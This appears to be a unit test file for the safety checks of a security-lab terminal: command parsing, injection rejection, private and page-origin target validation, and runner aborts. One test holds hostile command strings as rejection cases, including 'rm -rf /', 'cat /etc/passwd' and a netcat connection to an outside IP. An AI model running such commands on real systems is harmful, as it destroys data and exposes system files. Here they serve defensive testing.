// Unit tests for REDLAB terminal parser, target safety, and execution runner per SPEC §15
import { describe, it, expect, vi } from "vitest";
import { parseCommand, isPrivateOrLocalhost, isPageOrigin, isAllowedTarget, TerminalSession } from "../lib/terminal";
import { ScenarioRunner } from "../lib/runner";
import * as apiModule from "../lib/api";

describe("Terminal Command Parser & Safety Validation", () => {
  it("parses valid commands and argument tokens", () => {
    const res = parseCommand("run auth-burst target=127.0.0.1 attempts=5");
    expect(res.command).toBe("run");
    expect(res.args).toEqual(["auth-burst", "target=127.0.0.1", "attempts=5"]);
  });

  it("handles empty lines cleanly", () => {
    const res = parseCommand("   ");
    expect(res.command).toBe("empty");
    expect(res.args).toEqual([]);
  });

  it("strictly rejects command injection characters (;&|`$><)", () => {
    const dangerous = [
      "run auth-burst; rm -rf /",
      "run recon-probe && cat /etc/passwd",
      "run test | nc 1.2.3.4 4444",
      "run `id`",
      "run $(whoami)",
      "run test > output.txt",
    ];

    for (const cmd of dangerous) {
      const res = parseCommand(cmd);
      expect(res.command).toBe("error");
      expect(res.error).toContain("Command injection characters");
    }
  });

  it("validates private subnets and loopback addresses", () => {
    expect(isPrivateOrLocalhost("localhost")).toBe(true);
    expect(isPrivateOrLocalhost("127.0.0.1")).toBe(true);
    expect(isPrivateOrLocalhost("127.0.0.1:8000")).toBe(true);
    expect(isPrivateOrLocalhost("10.0.1.5")).toBe(true);
    expect(isPrivateOrLocalhost("192.168.1.100")).toBe(true);
    expect(isPrivateOrLocalhost("172.16.5.10")).toBe(true);
    expect(isPrivateOrLocalhost("172.31.255.255")).toBe(true);
  });

  it("strictly rejects public/non-private internet targets", () => {
    expect(isPrivateOrLocalhost("google.com")).toBe(false);
    expect(isPrivateOrLocalhost("8.8.8.8")).toBe(false);
    expect(isPrivateOrLocalhost("1.1.1.1:8000")).toBe(false);
    expect(isPrivateOrLocalhost("example.org")).toBe(false);
  });

  it("executes terminal session commands", async () => {
    const mockScenarios = [
      { id: "auth-burst", name: "Authentication Burst", is_control: false, category: "authentication", purpose: "Test auth threshold" },
      { id: "auth-control", name: "Authentication Control", is_control: true, category: "authentication", purpose: "Test below threshold" },
    ];

    const session = new TerminalSession({
      getScenarios: vi.fn().mockResolvedValue(mockScenarios),
      getStatus: vi.fn().mockResolvedValue({ connected: true, sourceIp: "127.0.0.1", isBlocked: false }),
    });

    // Test help
    await session.execute("help");
    expect(session.lines.some((l) => l.text.includes("Available Commands"))).toBe(true);

    // Test list
    await session.execute("list");
    expect(session.lines.some((l) => l.text.includes("auth-burst"))).toBe(true);
    expect(session.lines.some((l) => l.text.includes("[CONTROL]"))).toBe(true);

    // Test info
    await session.execute("info auth-burst");
    expect(session.lines.some((l) => l.text.includes("Test auth threshold"))).toBe(true);

    // Test status
    await session.execute("status");
    expect(session.lines.some((l) => l.text.includes("127.0.0.1"))).toBe(true);

    // Test status with unknown IP
    const unknownSession = new TerminalSession({
      getScenarios: vi.fn().mockResolvedValue([]),
      getStatus: vi.fn().mockResolvedValue({ connected: true, sourceIp: "Unknown / Not resolved", isBlocked: false }),
    });
    await unknownSession.execute("status");
    expect(unknownSession.lines.some((l) => l.text.includes("Unknown / Not resolved"))).toBe(true);

    // Test public target rejection in run command
    await session.execute("run auth-burst target=attacker.com");
    expect(session.lines.some((l) => l.text.includes("SAFETY VIOLATION"))).toBe(true);
  });
});

describe("Scenario Runner Execution & Safety", () => {
  it("stops immediately when aborted via AbortController", async () => {
    const runner = new ScenarioRunner();

    vi.spyOn(apiModule.redlabApi, "createRun").mockResolvedValue({
      run_id: "RUN-TEST-01",
      plan: [
        { method: "POST", path: "/lab/login", delay_ms: 100 },
        { method: "POST", path: "/lab/login", delay_ms: 100 },
      ],
    });
    vi.spyOn(apiModule.redlabApi, "cancelRun").mockResolvedValue({ status: "cancelled" });

    const runPromise = runner.runScenario("auth-burst");
    runner.stop();

    await expect(runPromise).rejects.toThrow("Execution stopped by operator");
    expect(runner.isRunning).toBe(false);
  });

  it("halts execution when receiving 409 run_cancelled or budget exceeded", async () => {
    const runner = new ScenarioRunner();

    vi.spyOn(apiModule.redlabApi, "createRun").mockResolvedValue({
      run_id: "RUN-TEST-409",
      plan: [{ method: "POST", path: "/lab/login", delay_ms: 0 }],
    });

    const error409 = new Error("run_cancelled");
    error409.status = 409;
    error409.data = { error: "run_cancelled" };
    vi.spyOn(apiModule, "redlabFetch").mockRejectedValue(error409);

    await expect(runner.runScenario("auth-burst")).rejects.toThrow("Run terminated by control plane");
    expect(runner.isRunning).toBe(false);
  });
});

describe("REDLAB API client credentials", () => {
  it("sends same-origin credentials so site Basic auth is forwarded", async () => {
    vi.restoreAllMocks(); // earlier runner tests spy on redlabFetch
    const fetchMock = vi.fn().mockResolvedValue({
      ok: true,
      headers: { get: () => "application/json" },
      json: async () => ({}),
    });
    vi.stubGlobal("fetch", fetchMock);
    try {
      await apiModule.redlabFetch("/lab/health", { baseUrl: "http://127.0.0.1:8000" });
      expect(fetchMock.mock.calls[0][1].credentials).toBe("same-origin");
    } finally {
      vi.unstubAllGlobals();
    }
  });
});

describe("Page-origin targets", () => {
  const renderLoc = { protocol: "https:", hostname: "sentinel-x.onrender.com", host: "sentinel-x.onrender.com", port: "", origin: "https://sentinel-x.onrender.com" };
  const twoPortLoc = { protocol: "http:", hostname: "192.168.1.20", host: "192.168.1.20:9000", port: "9000", origin: "http://192.168.1.20:9000" };

  it("accepts the page's own host in host, host:port and URL forms", () => {
    expect(isPageOrigin("sentinel-x.onrender.com", renderLoc)).toBe(true);
    expect(isPageOrigin("SENTINEL-X.onrender.com", renderLoc)).toBe(true);
    expect(isPageOrigin("sentinel-x.onrender.com:443", renderLoc)).toBe(true);
    expect(isPageOrigin("https://sentinel-x.onrender.com", renderLoc)).toBe(true);
    expect(isPageOrigin("https://sentinel-x.onrender.com/attack/", renderLoc)).toBe(true);
    expect(isPageOrigin("192.168.1.20:9000", twoPortLoc)).toBe(true);
  });

  it("rejects other hosts, ports and schemes", () => {
    expect(isPageOrigin("evil.onrender.com", renderLoc)).toBe(false);
    expect(isPageOrigin("sentinel-x.onrender.com.evil.com", renderLoc)).toBe(false);
    expect(isPageOrigin("sentinel-x.onrender.com:8443", renderLoc)).toBe(false);
    expect(isPageOrigin("http://sentinel-x.onrender.com", renderLoc)).toBe(false);
    expect(isPageOrigin("user@sentinel-x.onrender.com", renderLoc)).toBe(false);
    expect(isPageOrigin("", renderLoc)).toBe(false);
    expect(isPageOrigin("sentinel-x.onrender.com", undefined)).toBe(false);
  });

  it("isAllowedTarget allows private targets and the page origin only", () => {
    expect(isAllowedTarget("127.0.0.1", renderLoc)).toBe(true);
    expect(isAllowedTarget("10.0.0.5", renderLoc)).toBe(true);
    expect(isAllowedTarget("sentinel-x.onrender.com", renderLoc)).toBe(true);
    expect(isAllowedTarget("8.8.8.8", renderLoc)).toBe(false);
    expect(isAllowedTarget("google.com", renderLoc)).toBe(false);
  });

  it("terminal run accepts the page origin as target", async () => {
    vi.stubGlobal("window", { location: renderLoc });
    try {
      const onRun = vi.fn().mockResolvedValue(undefined);
      const session = new TerminalSession({
        getScenarios: vi.fn().mockResolvedValue([{ id: "auth-burst", name: "Auth", is_control: false }]),
        onRun,
      });
      await session.execute("run auth-burst target=sentinel-x.onrender.com");
      expect(onRun).toHaveBeenCalled();
      await session.execute("run auth-burst target=8.8.8.8");
      expect(onRun).toHaveBeenCalledTimes(1);
      expect(session.lines.some((l) => l.text.includes("SAFETY VIOLATION"))).toBe(true);
    } finally {
      vi.unstubAllGlobals();
    }
  });

  it("runner sends page-origin targets to the page origin, not :8000", async () => {
    vi.restoreAllMocks();
    vi.useFakeTimers();
    vi.stubGlobal("window", { location: renderLoc });
    try {
      vi.spyOn(apiModule.redlabApi, "createRun").mockResolvedValue({
        run_id: "RUN-ORIGIN",
        plan: [{ method: "GET", path: "/lab/ping", delay_ms: 0 }],
      });
      vi.spyOn(apiModule.redlabApi, "updateRun").mockResolvedValue({});
      vi.spyOn(apiModule.redlabApi, "getRun").mockResolvedValue({ state: "completed", observed: { requests: 1 } });
      const fetchSpy = vi.spyOn(apiModule, "redlabFetch").mockResolvedValue({});

      const runner = new ScenarioRunner();
      const done = runner.runScenario("auth-burst", { target: "sentinel-x.onrender.com" });
      await vi.runAllTimersAsync();
      await done;

      const stepCall = fetchSpy.mock.calls.find(([path]) => path === "/lab/ping");
      expect(stepCall[1].baseUrl).toBe("https://sentinel-x.onrender.com");
    } finally {
      vi.useRealTimers();
      vi.unstubAllGlobals();
      vi.restoreAllMocks();
    }
  });
});
